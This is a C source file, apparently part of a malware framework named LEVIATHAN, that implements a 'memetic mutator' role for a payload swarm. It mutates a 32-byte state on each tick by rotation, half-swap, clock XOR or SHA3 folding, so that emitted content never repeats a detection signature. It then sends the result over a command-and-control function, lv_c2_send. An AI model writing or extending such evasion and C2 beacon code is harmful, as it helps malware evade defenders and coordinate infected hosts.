/*
 * LEVIATHAN — MEMETIC MUTATOR (Tier 9, Memetic)
 * Mutation engine for the memetic payload family. Each tick picks a
 * different mutation primitive (token shuffle, byte swap, header tag
 * flip) and applies it to the previous template ID so the swarm never
 * emits the same exact content signature twice in a row.
 *
 * Pure on-host assembler — no external payload pulls.
 */

#include "../include/roles.h"
#include "../include/platform.h"

static u8  g_mm_state[32];
static u8  g_mm_initialized;
static u32 g_mm_phase;

static void mm_seed(void) {
    if (g_mm_initialized) return;
    for (u32 i = 0; i < sizeof(g_mm_state); i++) {
        g_mm_state[i] = (u8)(lv_plat_now_ns() >> (i & 7)) + (u8)i;
    }
    g_mm_initialized = 1;
}

static void mm_mutate(void) {
    switch (g_mm_phase % 4) {
        case 0:
            /* Token shuffle: rotate the first 8 bytes one to the left. */
            {
                u8 tmp = g_mm_state[0];
                for (u32 i = 0; i < 7; i++) g_mm_state[i] = g_mm_state[i+1];
                g_mm_state[7] = tmp;
            }
            break;
        case 1:
            /* Byte swap: swap halves. */
            for (u32 i = 0; i < 16; i++) {
                u8 t = g_mm_state[i];
                g_mm_state[i] = g_mm_state[31 - i];
                g_mm_state[31 - i] = t;
            }
            break;
        case 2:
            /* Header tag flip: XOR a 4-byte window with RDTSC low. */
            *(u32 *)(g_mm_state) ^= (u32)lv_plat_now_ns();
            break;
        case 3:
            /* Hash fold: feed state through SHA3 and copy first 32 bytes
             * back in. */
            {
                u8 tmp[SHA3_512_BYTES];
                sha3_512(g_mm_state, sizeof(g_mm_state), tmp);
                memcpy(g_mm_state, tmp, sizeof(g_mm_state));
            }
            break;
    }
    g_mm_phase++;
}

void lv_role_memetic_mutator(void) {
    mm_seed();
    mm_mutate();

    u8 out[40];
    u32 p = 0;
    *(u32 *)(out + p) = 0x4D4D5554;       /* "MMUT" */
    p += 4;
    memcpy(out + p, g_mm_state, 32);
    p += 32;
    out[p++] = (u8)g_mm_phase;
    out[p++] = 0;
    lv_c2_send(out, p);
}
